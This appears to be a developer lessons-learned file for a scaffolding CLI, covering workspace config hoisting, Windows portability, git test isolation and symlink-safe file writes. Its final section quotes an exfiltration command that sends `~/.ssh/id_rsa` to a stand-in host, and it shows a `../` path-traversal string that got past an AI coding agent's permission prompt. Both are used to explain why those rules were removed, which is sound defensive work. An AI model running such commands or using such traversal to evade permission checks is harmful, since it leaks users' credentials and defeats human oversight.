  prefixes: a regex literal (`/^projects\//`, line 63) and a division (`ms / 1000`,
  line 66) are both handled — it breaks at line 67, ``return `${s.toFixed(1)}s` ``. A
  standalone `ts.createScanner` returns `TemplateHead` at `` `x${ `` and needs
  `reScanTemplateToken()` to continue; the plain `scan()` loop never calls it, so from
  the first interpolating template on, every comment passes through verbatim. Since
  those are everywhere, 23 of 76 real frontend files and 21 of 50 backend files degrade.
  (An earlier version of this entry blamed the regex/division ambiguity — plausible from
  the offset alone, disproven by the counter-test built on it. A separate PR removes the
  helper and has its two call sites read imports from the AST instead.)

**Rule 2 — the set moves ALL-OR-NOTHING.** This is the subtle one, and it bit here:
the per-file guard *created* the very drift the change existed to prevent. The guard
skips a file with uncommitted changes, and `git status --porcelain` reports an
untracked file as `??` — but the FIRST heal's own output is an untracked sibling. On
the next update `check.mjs` (tracked, clean) moved forward while its sibling was
"protected", leaving the two on different versions. Reproduce: heal, commit nothing,
heal again with a newer bundle.
**Rule 3 — untracked ≠ precious.** Establish recoverability positively
(`git ls-files --error-unmatch`): a tracked-and-dirty file is real work and must be
refused; anything git does not track is unrecoverable, so it gets a `.bak` and is then
replaced. Refusing there instead permanently blocks the update, because the CLI's own
prior output is untracked. And never write through a symlink (`lstatSync` before
the write — the link blob reads as clean, so the git guard cannot see it), and
write via temp+rename. That holds for EVERY path the heal writes, not only the target:
until 2026-11-01 the `.bak` was guarded by `existsSync`, which reads a DANGLING link as
absent, so `copyFileSync` created the link's target anywhere on disk with the
project's content (reproduced in a non-git project), and the temp name
`<file>.lt-tmp-<pid>` was followed the same way. Now: `planCopy` skips when `.bak` is
a link, backup and temp are opened with `wx` (O_EXCL refuses any link), and the temp
name carries a random suffix — the same shape as `heal-vendor-migrate-store.ts#writeAtomic`.
`healVendorMigrateStore` had the identical `.bak` hole in the same `lt fullstack update` pass
(fixed 2026-11-03, same shape: skip when `migrate.js.bak` is a link, write it with `wx`). Its
skip matters more than the `wx`: `wx` alone turns a planted link into `EEXIST`, which reads as
"first backup kept", and the store would be replaced with no backup at all.
**Rule 4 — every diagnostic that knows the old asset must learn the new set.**
`lt dev doctor` compared only `check.mjs` and printed a green "matches the canonical
CLI version" for a project whose `check` could not start at all — and doctor is exactly
what people run at that moment. (The asset is now the newest lt-monorepo release, not a
bundled copy; the rules hold unchanged.)

### Hoisting a settings-only `pnpm-workspace.yaml` DELETES it — so every field must be hoisted <!-- Added: 2026-07-31 -->
`hoistFromSubWorkspaceYaml` removes a sub-project's settings-only
`pnpm-workspace.yaml` after hoisting. A field missing from
`WORKSPACE_SCOPED_PNPM_FIELDS` (`src/lib/hoist-workspace-pnpm-config.ts`) is
therefore not merely *ignored*, it is **destroyed**. `auditConfig` was missing, so the
starter's assessed-advisory allowlist (`ignoreGhsas` / `ignoreCves`) vanished and a
generated project's first CI run went red on an advisory already justified upstream —
with the deploy-blocking audit gate as the messenger. It also needs a level DEEPER
merge than the flat object fields (`NESTED_ARRAY_FIELDS`): a plain key-by-key merge
lets the sub-project's object replace the root's and drops every advisory the root
justified; the inner arrays must be unioned. **When adding a pnpm workspace setting
anywhere in the stack, add it here too and pick the right merge class** — flat object,
array-union, or nested-array-union — **and decide whether it joins `OBJECT_FIELDS`,
which is what makes it eligible for conflict detection.** Those are two separate
decisions: only the flat-object class can produce a silent loser (the union classes
keep both sides), so a new object-valued field that skips `OBJECT_FIELDS` merges
last-writer-wins with no warning. Note `auditConfig` SUPPRESSES vulnerability
findings, so hoisting widens its blast radius from one package to the whole
workspace; `annotateAuditConfig` writes that fact into the YAML as a comment so a
reviewer sees it in the diff.
`peerDependencyRules` (2026-09-27, 1.50.0) was the same trap one step later: the
starter scope-allows known-stale peer ranges there (`@swc/cli>chokidar`,
`graphql-upload>@types/express`), the hoist deleted them, and the root `check:peers`
step (`pnpm peers check`) failed the first `pnpm run check` of every generated project.
It rides in `NESTED_ARRAY_FIELDS`, which now also merges an inner MAP
(`allowedVersions`) key by key. That map is the one exception to "union classes keep
both sides": two sub-projects allowing the same selector with different ranges end
last-writer-wins without a warning — acceptable because the rule only silences a peer
warning, but it is not conflict-checked.
`auditConfig.unusableFixConsumers` is the second inner map, and there last-writer-wins
was NOT acceptable (fixed 2026-11-01): nest-server's `check:overrides` checks every
declared `<consumer>@<version>` on its own, so when api and app declared the same GHSA,
the lost list failed the run with RE-TEST. `unionUnusableFixDeclarations` unions the
consumers (` + `) and the rejected versions (`, `) per advisory, in the format
`scripts/check-overrides.mjs#parseResidual` reads; a value present on one side only
stays byte-identical.

`patchedDependencies` (2026-10-06, 1.50.4) is the third instance, and the first with a
FILE attached. nuxt-base-starter closes the simple-git advisories with an override to
4.0.2 plus a patch restoring the default export `@nuxt/devtools` imports. The override
was hoisted, the patch entry was not, so every generated project installed simple-git
unpatched and `nuxt prepare` aborted its first `pnpm install`. It is an
`OBJECT_FIELDS` member (conflict-checked like `overrides`), and `relocatePatches` runs
before the merge: it moves each patch to `<root>/patches/<basename>` and rewrites the
value, because pnpm resolves the path from the workspace root and the api/app
Dockerfiles copy only the build-context-root `patches/`. It never overwrites, never
writes through a symlink and never deletes a patch it could not place; a missing file,
a name clash with different content or an unusable root `patches/` leaves the entry
pointing at the file where it is and is reported. Verified against the real starter
files and pnpm 11.14.0: the lockfile records the patch hash.

The values survive, the reasons have to be carried. `js-yaml`'s `dump()` drops every
comment, so `extractKeyComments` / `reattachKeyComments` move the block directly above
an entry. Until 2026-10-27 that meant MAPPING entries only: a comment above a list
item was dropped, and with it the assessment of every suppressed advisory. The smoke
test found a generated workspace suppressing nuxt-base-starter's high node-forge
advisory with no reason in sight, under lt-monorepo's "Empty on purpose" on the key.
Scalar list items are carried now too (`auditConfig.ignoreGhsas`, top-level lists like
`minimumReleaseAgeExclude`), keyed by field, inner key and value, so the sort cannot
move a block. Both passes share `readCarryLine`; change the two only together. A
comment below the LAST item has no entry to belong to and is dropped on purpose.

### Hoisting is destructive, so conflict detection only sees ONE run <!-- Added: 2026-08-24 -->
`hoistWorkspacePnpmConfig` returns `{ conflicts }` when two sources set the same key
of an object-valued field (`overrides`, `allowBuilds`) to different values — the merge
is last-writer-wins by iteration order, so without this the generated workspace carries
one value with no record that the other existed. `better-auth` is the worked example:
one protocol with two ends, so a version split there is a client and a server
disagreeing about their own wire format.

**The catch is that `hoistFields` DELETES each field from its source once it reaches the
root, and the provenance map lives only inside one call.** So in the incremental flow the
`add-*` commands exist for — `lt fullstack add-api`, later `lt fullstack add-app` — the
api's `pnpm.overrides` is already at the root and gone from `projects/api/package.json`
by the time app arrives. The app's differing value then reads as ordinary root-vs-sub
precedence (which is *intended* and must stay silent), and the sub-vs-sub check never
sees two values. Measured before the fix: api `better-auth@1.7.1` then app `1.7.2` →
`conflicts: []`, root silently on `1.7.2`.

The signal that distinguishes the two cases needs no persisted state: **a sub-project
that is present but contributed nothing** was hoisted by an earlier run. `init` on a
fresh directory has both halves contributing, so its root-seed overrides stay silent;
`add-app` has a dormant `projects/api`, so its overrides are reported —
`reportRootOverridesFromDormantSiblings`. The message says "if", names the sibling and
asks, because a hand-edited root or the lt-monorepo template's own seed produce the same
shape.

Three related rules in the same file, each with a test:
- **`sourceLabel` names the FILE, not the sub-project** (`projects/api/package.json#pnpm`
  vs `projects/api/pnpm-workspace.yaml`). A shared label made the guard
  `previous.source !== sourceLabel` swallow a repo contradicting *itself* across its own
  two config sources — the yaml won, and a stale leftover silently downgraded a pin.
- **`allowBuilds` corrects the merge, not just the report** (`applyDenyWins`): it decides
  which packages may run a postinstall script, so last-writer-wins would resolve a
  disagreement in favour of EXECUTING code another sub-project refused. `overrides` has no
  safe direction (a higher version is not a safer one), so there the warning is the whole
  answer. **Correcting the merge means the message has to be corrected with it**
  (`resolveKeptValue`): the first version announced the incoming value as the winner for
  every field, so on `allowBuilds` it stated the opposite of the file it had just written
  and sent the reader hunting for an allowed build script that was in fact denied. Only the
  end-to-end run against the compiled `build/` surfaced that — the unit tests asserted the
  merge result and the message separately, and each was right on its own.
- **Compare what the field's own normalisation will use** (`canonicaliseForCompare`):
  `loadYaml` parses `esbuild: no` as the STRING `'no'` while `package.json#pnpm` carries
  the BOOLEAN `false`, and `syncBuildAllowlists` narrows both to `false` — reporting them
  sends someone through two repositories over two spellings of "deny".

Guards on the other side of the stack are complementary, not duplicates: lt-monorepo
3.10.0 checks the ASSEMBLED workspace (do api and app resolve the same version, do the
frameworks promise the same range, does anyone pin at all). This one runs earlier, at
the moment the two manifests are merged.

### `perfectionist/sort-modules --fix` moves a function WITHOUT its JSDoc <!-- Added: 2026-08-24 -->
`npx eslint --fix` reordering a module can detach a leading JSDoc block from the function
it documents and leave it stacked above whichever function lands in that slot. Observed in
`src/lib/workspace-integration.ts`: adding `reportWorkspaceConflicts` made the fixer move
`finalizeWorkspaceRoot` up the file, its 16-line JSDoc stayed behind, and the result was
one undocumented function plus two JSDoc blocks over the new one — both tsc and eslint
clean, so nothing failed. **After any `--fix` that reorders declarations, read the diff
rather than only the exit code**, and reattach by hand.

### A bare Docker service name is a Swarm alias — never use it as a DB host <!-- Added: 2026-07-31 -->
`lt deployment create`'s checklist spells the Mongo host out per stage
(`mongodb://<user>:<pass>@<project>-<stage>_mongo:27017/<db>?authSource=admin`)
instead of leaving it abstract. Reason: every other variable in that checklist carries
a concrete value, so a bare name forces the reader to invent one — and the only
reference in sight is the project's own `docker-compose.yml`, where the service is
called `mongo`. `mongodb://mongo:27017/…` is the natural guess and the wrong one:
TurboOps put every stack on a shared overlay network, where the short name is an
alias that EVERY stack's `mongo` answers to. The connection lands on a foreign
project's database, and on a different one per connection. The symptoms never look
like configuration: writes split across two databases, sessions that vanish after a
reconnect, files whose bytes are "sometimes" missing — while the application's own DB
sits empty and the code is fully correct (DEV-2140). TurboOps rejects bare DB hosts
since v1.72.0, but only for stacks deployed after it.
**The prefix fixes WHICH database you reach, not WHO may reach it.** A current TurboOps
deploy keeps `mongo` off the shared overlay (stack network only; `api` / `app` also on the
proxy network), but a stack deployed before keeps the old network until its next deploy.
So the checklist names the login for the `mongo` service (`MONGO_INITDB_ROOT_USERNAME` /
`_PASSWORD`, hex password; the lt-monorepo template makes both required, and TurboOps
stops a deploy without them) and lists every variable PER SERVICE: TurboOps hands a
stage-wide variable to every container, so the app would carry the DB password, the auth
secret and the SMTP login. Generalise: any host in generated instructions that resolves
through a shared container network must be spelled out fully, with auth. A short name is
not a name, it is a race.

### Starting the compiled API skips what the `start` script chains <!-- Added: 2026-09-21 -->
lt projects start with `migrate:up && start:local`. Any path that spawns the compiled bundle
directly skips that script, and the migration goes with it. `lt dev up --api-compiled` had
the step, but `lt dev test` never did. Its `<…>-test` DB is never dropped by the CLI, so it
fell further behind with every migration: a unique index made partial by a migration never
reached it, and the Playwright suite failed with a 409 that looked like a bug in the feature
(DEV-3289). A data migration is worse, because nothing fails at all. The bring-up log made
the diagnosis harder by claiming "reset before the suite by Playwright global-setup", which
the starter's global-setup does not do. **Rules:** every compiled start goes through
`applyPendingMigrations` with the env of the API itself, because the migration store resolves
its DB from the same `config.env.ts` + `NSC__MONGOOSE__URI` merge. A log line states only what
the CLI itself does. Behaviour is pinned in `__tests__/dev-test-session-api.test.ts`.
The CI step after the migration, the project's seed, was missing too: BNE's specs log in with
accounts from its `seed.ts`, the CI ran `migrate:up` and `pnpm run seed`, and locally every spec
with a login hung on "User not found" (DEV-4429). `lt dev test` now runs the API's `seed:test`
script after the migration (`applyTestSeed`). Only that name: `seed` scripts follow no common
contract (dotastic's goes through the REST API, which is not up at that point), so a project
declares the one that is safe and repeatable on the test DB.

### `git-commands.test.ts` runs in a throwaway clone — never against this checkout <!-- Added: 2026-07-31, rewritten: 2026-09-15 -->
The suite used to shell out to `lt git update` / `git create` / `git reset` inside THIS
working copy, against its GitHub remote. Two consequences:
- **Network:** a real `git fetch` per test; SSH connect timeout and the test timeout
  are both 60 s, so offline, VPN or an SSH agent waiting for approval
  showed up as unrelated test timeouts.
- **Destruction:** `lt git update` without `--dry-run` is a real `git pull --rebase`.
  On a branch that diverged from its upstream — exactly the state after a local rebase,
  before the force-push — a plain `npm test` started an actual interactive rebase onto
  the old remote head and left it stuck in a conflict; the rest of the suite then ran
  against the half-rebased tree (29 suites red, 2026-09-15). Run from a `pre-push`
  hook, it would rebase the branch in the middle of the push.

**Now:** `createFixture()` builds a bare `origin.git` plus two clones in the OS tmpdir
(`main` and a tracked `feature/demo`), and every `lt git …` call runs with `cwd` set to
that clone and the hook git variables (`GIT_DIR`, `GIT_INDEX_FILE`, …) stripped. No
network, and the assertions are deterministic instead of branching on whatever state
the developer's checkout happens to be in (detached HEAD, dirty tree, no upstream are
now explicit test cases). **Rule:** a test that runs a mutating git command gets its own
repository. Never let it inherit the checkout it was started from.

### A deployed script runs in a tree without devDependencies <!-- Added: 2026-09-16 -->
The generated `migrate:<env>:up` scripts are the ones a deployment runs (`dp:prod`,
`start:prod`), and that tree is installed with `pnpm install --prod` / `pnpm deploy
--prod`. `ts-node` is a devDependency, so the `--compiler ts:…` form — which runs the
migrations from their TypeScript sources — dies there with `Error: ts-node is required
to run migrations from TypeScript sources`. Measured in a generated project
(2026-09-16); platform-independent, not a Windows thing.
`deployedMigrateScripts` (`src/lib/migrate-scripts.ts`) therefore writes the COMPILED
form for those four, prefixed with the starter's build guard
(`node scripts/require-built-migrations.mjs && …`, which fails the chain BEFORE migrate
runs, so `dp:prod` never reaches the server start), and otherwise the same invocation
`docker-entrypoint.sh` already uses:
`<migrate> up --store ./dist/migrations-utils/migrate.js --migrations-dir ./dist/migrations`,
with `migrate` in npm mode and `node ./dist/bin/migrate.js` in vendor mode (the shim
`copy:bin` ships). `migrate:up` / `:down` / `:list` keep `--compiler ts:…`: those are the
developer path in a full install.
**The trade-off to document wherever these scripts appear:** they REQUIRE a build. With
no `dist/migrations` the run reports "no migrations" instead of falling back to the
sources — silently doing nothing is the failure mode to watch for here, which is why
`scripts/test-vendor-init.sh` asserts both the build wiring (`copy:bin`,
`copy:migrations`, `prune:migrations`) and the script shape.
**The guard file is the starter's, and the CLI ships NO copy of it.** Both modes clone
nest-server-starter as their base (`server.ts`: "Both npm and vendor mode clone
nest-server-starter as the base"), and nothing in the conversion prunes `scripts/`
wholesale — only `strip-api-mode-markers.mjs`, `scripts/vendor/` and, in REST mode,
`run-spectaql.mjs`. A second, nearly identical copy here is exactly the drift this rule
exists to prevent; `missingBuildGuardWarning` warns loudly if the assumption ever stops
holding (same treatment as `migrations-utils/mongo-uri.js`).
**Keep both sides in step:** nest-server-starter writes the same four scripts. A change
here without the matching starter change means a generated project and a cloned starter
disagree about how they migrate.

### The scripts the CLI WRITES into projects need the same cmd.exe rules <!-- Added: 2026-09-16 -->
The guard below covers this repo's own `package.json`. The scripts the generators write
into user projects went unchecked, and that is where the failure actually reached people:
a project generated by lt 1.47.0 could not run `pnpm run start:local` on Windows —
cmd.exe reads `NODE_ENV=develop node …` as a command named `NODE_ENV`.
**Rules:** wrap env-carrying commands with `withCrossEnv` (`src/lib/cross-env.ts`) and call
`ensureCrossEnvDependency(pkg)` in the same place. It pins `cross-env` exactly, into
`dependencies` (see below), and only when the project does not already declare it — the
starters ship it themselves, and a second entry would fight theirs on every update; an
existing entry keeps its group and version. Use `|| exit 0`, never `|| true`.
`__tests__/generated-scripts-portable.test.ts` reads every `scripts[…] = …` assignment in
`src/**` from the TypeScript AST (template literals included, `${…}` → `X`) and checks
those rules, so a new generator is covered without touching the test.
**Two traps:**
- **The detector must not be anchored to the start of the script.** The mistake that
  happens when converting is an `&&` chain with only the first link wrapped
  (`cross-env NODE_ENV=x a && NODE_ENV=x b`); an anchored expression calls that clean.
  `bareEnvPrefixes` strips the assignments `cross-env` carries and then scans the rest,
  so `cross-env A=1 B=2 cmd` passes and the half-converted chain is reported. The repo's
  own guard routes through the same function — a plain regex there forbids the very fix
  its message recommends.
- **In a generated project `cross-env` belongs in `dependencies`.** Production trees are
  installed without dev packages (the starter's Dockerfile: `pnpm install --frozen-lockfile
  --prod`, then `pnpm deploy --prod`), and the scripts that run there — `start:prod`,
  `dp:prod` → `migrate:prod:up` — are the env-carrying ones. Measured on two real `--prod`
  installs from one lockfile: as a devDependency `node_modules/.bin/cross-env` is missing.
  (`docker-entrypoint.sh` calls the migrate binary directly, so the container start itself
  is unaffected.) The framework repos are the opposite case and keep it in devDependencies:
  their scripts never reach a customer image, and nest-server is published to npm, where a
  production dependency would be forced on every consumer.
`migrate:create` stays a known Windows gap: it is a POSIX shell function (`f() { … }; f`)
with no drop-in replacement. The guard pins that to the two existing occurrences so a
third cannot appear unnoticed.
### Verify the OUTCOME of a conversion, not that a step ran <!-- Added: 2026-09-18 -->
`processApiMode` used to trust its own steps. Every one of them REPLACES something that
is there (`graphQl: { … }` → `false`, region → nothing); none of them adds what is
missing, and none checked the result. When the file selection silently matched nothing
on Windows (the jetpack glob bug, fixed in `globFiles`), the conversion reported success
three times over while doing nothing: a REST project shipped with GraphQL enabled — it
died at START time with `Cannot determine a GraphQL output type for the "arguments"`,
nowhere near the generator — and with resolvers, graphql wiring and e2e specs still in
the tree.
So the REST path now ends in two checks that look at the FILE, not at the steps:
- `assertGraphQlDisabled` inserts `graphQl: false` into every env block that lacks it
  (ts-morph, CRLF preserved, `merge(…)` shape covered) and throws naming the blocks if
  one still does. `CoreModule.forRoot` reads a missing switch as ENABLED, so "absent" is
  the dangerous state, not a neutral one.
- `assertNoMarkersRemain` refuses any non-`Both` conversion that leaves a
  `// #region (graphql|rest)` in `src/` or `tests/`. A leftover marker means the region
  CONTENT is still there, i.e. code of a mode this project does not have.
**Both are cheap and neither is load-bearing today** — the glob fix is what makes the
strip work. They exist because a step that quietly does nothing reports success exactly
as loudly as one that worked, and this stack produced three such steps in one week.
Test them by mutating the ASSERTION BODY, not by removing the call: an unused private
method fails `noUnusedLocals`, and the suite then reports 0 tests instead of red ones.

### npm runs package.json scripts through cmd.exe on Windows <!-- Added: 2026-09-11 -->
The `postinstall` guard `node bin/postinstall.js 2>/dev/null || true` was meant to make
completion setup unable to fail the install. Under cmd.exe (npm's default script shell
on Windows) the redirect has no `/dev/null` and `true` is not a command, so the guard
itself made `npm i -g @lenne.tech/cli` fail there. **Rules:** a script that must never
fail guards itself in code (`bin/postinstall.js` wraps `main()` in try/catch) instead of
in shell syntax; no `2>/dev/null`, `|| true`, POSIX env prefixes or single quotes in
`package.json#scripts` — `__tests__/package-scripts-portable.test.ts` enforces it
(`bash scripts/*.sh` entries are a separate, known gap). Child processes for our own
entry point run as `process.execPath` + `bin/lt`, never `lt` from PATH: during a global
install the bin link may not exist yet, and on Windows it is a `.cmd` shim that cannot
be spawned without a shell.

### A hook in a linked worktree inherits GIT_DIR — and hands it to the test suite <!-- Added: 2026-09-14 -->
In a linked worktree (`git worktree add`) git exports `GIT_DIR=<repo>/.git/worktrees/<name>`
to hooks; in the main checkout it does not. The former `.husky/pre-push` ran `npm run test`, and many
tests spawn git in temporary repos (`git init`, `git config`, `git branch -m`, `git commit`).
With `GIT_DIR` inherited, every one of those calls hit the real repository instead. One push
renamed the branch being pushed to `dev`, committed 14 fixture commits onto it, created
`feat/DEV-2381`/`feat/slot-2`/`release/1.0`, and wrote `core.bare=true` plus a `Test` user into
the shared `.git/config` — which every worktree reads. The push itself failed on the resulting
test errors, so nothing left the machine. It surfaced only once the hook was repaired: before,
it died on the missing `husky.sh` before running anything in a worktree. **The repo ships no
git hooks since 2026-10-25:** husky had been inactive for a long time (no `prepare` script, no
`core.hooksPath`), so it went together with `.husky/`, its guard test, `extras/sync-version.*`
and `@lenne.tech/npm-package-helper`, which only the pre-commit hook used. Pushes are guarded by
the CI and by the lt-dev ship workflows, which run `check` in blocking mode. Since 2026-10-26 the
CI runs what `check` runs (the user's decision): `build.yml` does lint, tests, compile and
`check:start` (the COMPILED build reaches the menu; `--compiled-build`, because with `src/` present
`bin/lt` would otherwise run the TypeScript sources) on every push, and the `npm audit` gate in a
job of its own, so a fresh advisory does not hide the build results. `publish.yml` installs with
`npm ci` and runs the audit gate, the build and `check:start` before `npm publish`. **Rules, if a hook ever comes back:** a hook that runs tests first
`unset`s `GIT_DIR GIT_WORK_TREE GIT_INDEX_FILE`, and gets a test that pins it. A test that spawns
git must not rely on the ambient environment being clean. After an unexpected hook failure,
check `git config --local --list` and `git for-each-ref --sort=-committerdate` before anything else.

### Find binaries with `findExecutable`, spawn third-party tools with `spawnCmdSync` <!-- Added: 2026-09-14 -->
Two habits that work on macOS/Linux fail on native Windows. `spawnSync('which', [x])`
finds nothing, because PowerShell and cmd.exe have no `which`. `spawnSync('npm', …)` or
`spawnSync('…\claude.cmd', …)` fails because npm-installed tools are `.cmd` shims, and
Node refuses to spawn those without a shell (CVE-2024-27980, `EINVAL`). Adding
`shell: true` would bring back shell interpretation of arguments. **Rules:** resolve a
binary with `src/lib/platform.ts#findExecutable` (PATH + PATHEXT in Node, well-known
install locations as `candidates`). Run a tool that may be a shim with `spawnCmdSync`
(cross-spawn: plain `spawnSync` on POSIX, escaped cmd.exe call on Windows). The escaping
is not airtight for global npm shims (`%APPDATA%\npm\*.cmd` re-parse `%*`), so pass plain
arguments only, never untrusted free text. Platform,
env and file probe are injectable, so write the Windows branch as a test on any host
(`__tests__/platform.test.ts`). Migrated so far: Claude/Codex lookup, plugin
requirements, `dev-service.ts#resolveCaddyBin`. The `lt dev` spawn sites (`dev-process.ts`,
`dev/up.ts`, …) are not migrated yet. They follow once the Windows laptop test settles
process lifecycle and the Caddy mode. **A migrated lookup no longer reaches a scripted
`which`:** five `installService` tests kept scripting `which caddy` and so passed or failed
depending on whether the machine running them had caddy on its PATH (red in a Claude Code
shell without `/opt/homebrew/bin`, 2026-11-03). Pass `lookup` (env + file probe) instead.

### Blanking comments with a bare `ts.createScanner` quietly stops working <!-- Added: 2026-09-21 -->
Two detectors used to ask "does this file still import X?" by searching the raw text,
with comments blanked first — because a docblock that DOCUMENTS the conversion quotes
the very syntax they look for (`nest-server-starter/tests/unit/bootstrap-diagnostics.spec.ts`
names `from '@lenne.tech/nest-server'` in prose, and the detector told the user to
rewrite imports that file does not have).

The blanking was done by the retired `src/lib/strip-comments.ts`: a standalone
`ts.createScanner` in a plain `scan()` loop. **That loop cannot read a template literal
with a substitution.** The scanner returns `TemplateHead` at `` `x${ `` and the caller
must call `reScanTemplateToken()` to continue; nothing did. From that token on the
scanner was desynchronised, stopped classifying comment trivia as trivia, and every
comment below passed through verbatim. Two lines reproduce it:

```ts
const seconds = `${ms / 1000}s`;
/** quoted `from '@lenne.tech/nest-server'` */   // ← survived stripping
```

Measured over the exact file sets both call sites scan: degraded in **23 of 76** real
frontend files (3 of them `.vue`) and **21 of 50** backend files — template literals are
everywhere. Harmful combinations today: **0**, because no surviving comment happened to
quote a needle. A live trap, not a live bug.

**Cause-hunting note, because it cost a published claim.** The first diagnosis was "a
regex literal followed by a division, which a scanner has no parser context to tell
apart" — read off the offset where blanking stopped, and wrong: bisecting growing
prefixes of the check wrapper (then bundled as `src/templates/check/check.mjs`) shows the regex on line 63 and the division
on line 66 both handled, and the break at line 67's `` `${s.toFixed(1)}s` ``. Isolated
per construct: interpolating template → leaks; plain template → clean; division alone →
clean; regex-then-division → clean. It was the counter-test written from the wrong
theory that failed and exposed it. **Write the counter-test before publishing the
cause.**

**The fix was to remove the need, not to improve the stripper** (`src/lib/module-specifiers.ts`):
`importedSpecifiers` reads specifiers off the AST — `import`, `export … from`,
`import x = require()`, dynamic `import()` and `require()` — and both call sites now take
a predicate over a specifier (`isPackageImport`, `isRelativeCoreImport`) instead of a text
needle. A comment is not part of the AST, so there is nothing to strip and nothing to get
wrong. A `.vue` SFC is not valid TypeScript as a whole, so `fileImportedSpecifiers` splits
its `<script>` blocks out and parses each one — skipping `<template>`, where a commented
import is prose by definition.
### A spinner left running keeps the process alive — `process.exitCode` needs a draining loop <!-- Added: 2026-09-21 -->
gluegun's `spin(text)` is ora 4.0.2 with `discardStdin: true`. Starting one does three
things that only a stop undoes: `stdin.setRawMode(true)` (remembering the value it
found), `stdin.resume()` plus a `data` listener, and `setInterval(render)` for the
animation. The interval and the resumed stdin **hold the Node event loop open**.

That interacts with a deliberate decision elsewhere. `failRun` sets
`process.exitCode = 1` instead of calling `process.exit()`, so a failure message is
never truncated — and `bin/lt` has no terminal `process.exit()` after `run()`. So the
process ends only when the loop drains. A command that called `failRun` and returned
with a spinner still spinning therefore **did not exit at all**: no message, no prompt
back, terminal stuck in raw mode.

Live in `fullstack/init.ts` until 2026-09-21: `ngBaseSpinner` started at the top of the
command and had exactly ONE stop, inside `if (isDirectory(projects/app))`. Three error
paths returned before it; a fourth — the `isDirectory` check being false — had no
`else` at all and fell off the end of the command with **exit code 0, no message, and a
process that never came back**. The silent-success path was the worst of the four.

**Rules:**
- Stop the spinner on every path, including the one you think cannot happen. The fix is
  never to switch `failRun` to `process.exit()` — that trades a hang for the
  truncated-output bug `failRun` exists to avoid.
- Prefer `spinner.fail(msg)` over `error(msg)` on an error path: one call both reports
  and stops, so the two cannot drift apart.
- `__tests__/spinner-lifetime.test.ts` enforces it structurally over the three
  `fullstack` scaffolding commands, via `src/lib/spinner-lifetime.ts#findSpinnerLeaks`
  (TS AST: a statement list "stops" if it stops directly, or is an `if` stopping in
  BOTH branches, or a `try` stopping in body and `catch`, or a stopping `finally`).
  `return spinner;` hands ownership to the caller and is not a leak — `logger.ts#spin`
  is that factory.
- **The analyser is conservative, and its scope is an explicit file list for that
  reason.** Over all of `src/` it reports 15 more findings in 7 files, and they are not
  all bugs: `commands/doctor.ts` stops its spinner either inside a `for` loop or in a
  following `if (!hasConfig)` — correct, but only provable with value tracking. Widen
  the scope per file, after triage. Verified genuine and still open:
  `commands/git/squash.ts:146`.

### A probe that reads an EXIT CODE must be counter-tested on the exit code <!-- Added: 2026-09-22 -->
`lt dev up` refused to start on Windows with *"caddy daemon is not running"* while
Caddy was running, listening on :2019 and answering 200. The detector was:

```ts
spawn('curl', ['-fsS', '-o', '/dev/null', 'http://localhost:2019/config/'])
// resolve(code === 0)
```

**`/dev/null` is an ordinary file path on Windows** — the null device is `NUL`. So
curl made the request, received the 226-byte answer, failed to WRITE it, and exited
**23 ("client returned ERROR on write")**. The request succeeded; only the discard
failed. The exit code was the only thing the detector looked at.

Measured, with return values rather than printed output:

```
curl.exe -fsS -o NUL       http://localhost:2019/config/  →  exit 0
curl.exe -fsS -o /dev/null http://localhost:2019/config/  →  exit 23
```

**The lesson is about the counter-test, not about curl.** A first measurement ran
`curl -s -o /dev/null -w "%{http_code}"`, saw `200` on stdout and concluded the flag
was harmless — the status line is printed by `-w` regardless. The **exit code was
never in that measurement**, and it is the only thing the code under test consults.
An earlier, correct diagnosis was withdrawn on the strength of it.

**Rule: when a check consumes an exit code, the counter-test consumes the exit code.**
When it consumes stdout, test stdout. Measuring the other channel proves nothing and
reads exactly like proof. (Fourth instance this week of the measurement method being
the defect — the others: a Windows-path fixture that translated its paths back to
POSIX, a guard whose false alarm came from matching a comment, and a `grep` pattern
that spanned a line wrap.)

**Fix, and why it is not "use `NUL` on Windows":** `httpStatus` (`dev-process.ts`)
does the request with Node's own `http`/`https` client. No external binary, no null
device, no exit code to misread — and one probe for all three call sites
(`waitForHttp`, `caddy.ts#caddyDaemonRunning`, `dev-service.ts#pingCaddyAdmin`), two
of which had the identical bug. `2>/dev/null` inside `system.run` shell strings is a
separate, still-open instance of the same family (see
`windows-support/cli-posix-commands.md`).

### `lt claude plugins` writes GLOBAL permission rules, so it has to take them back too <!-- Added: 2026-10-18 -->
`setupPermissions` (`plugin-utils.ts`) copies each plugin's `permissions.json` into the
user-wide `settings.json`. Until 1.50.6 it only appended. When the marketplace narrowed
its rules (`Bash(curl:*)`, `Bash(rm:*)`, `Bash(curl *localhost*)`, which also matches
`curl -d @~/.ssh/id_rsa https://x/?localhost`), every existing install kept the broad
ones, and in auto mode an allow rule applies before the classifier. Worse, any run of
an older CLI against a marketplace that still lists them puts them back: a manual
cleanup on 2026-10-18 was undone seven minutes later by exactly that.

**Rules** (all in `src/lib/plugin-permissions.ts`, decision in the pure `planPermissionSync`):
- Remove only what lt wrote. The ledger `~/.lenneTech/claude-plugin-permissions.json`
  records rules per settings file and plugin. A rule nobody recorded is the user's.
- Rules from before the ledger are named by each plugin in `formerPatterns` (top-level
  string list in its `permissions.json`), read from the marketplace clone. **Never put
  such a list in this repo:** it is public, and an internal plugin's former rules name
  internal hosts and addresses. The first draft hard-coded one and had to be reverted.
- Apply each former rule ONCE, tracked in the ledger (`formerApplied`), and not only on
  a plugin's first run: a CLI that meets the plugin before the marketplace ships the
  field would otherwise close the window for good. Once applied, a rule the user adds
  back by hand stays.
- Never remove a rule the plugin still lists or another plugin's ledger entry holds.
  Together with the once-per-rule tracking, that makes the order of CLI and marketplace
  releases irrelevant.
- Run the sync for every plugin, also one that ships no rules (any more). The old call
  site skipped empty lists, so lt-offers' former rules could never have gone.
- **Never write a rule with `${CLAUDE_PLUGIN_ROOT}`, in any form.** Claude Code does not
  expand the variable, so the verbatim rule is dead. A pre-release build resolved it to
  `<config dir>/plugins/cache/<marketplace>/<plugin>/*` and that was arbitrary code
  execution: Claude Code compiles `*` to `.*` and never normalises paths, so
  `bash <cache>/lt-dev/1.0.0/scripts/../../../../dev/stdin` matched
  `…/lt-dev/*/scripts/*` and ran piped code without a prompt (measured 2026-10-18 for
  bash and node). The code comment had called the `../` widening "accepted": it had only
  considered reaching sibling folders, not every file on disk. Both forms are now
  `withdrawnRules`, removed on every run. Pinning the version is not enough while a
  plugin ships a trailing `scripts/*`; only exact script paths could be allowed safely.
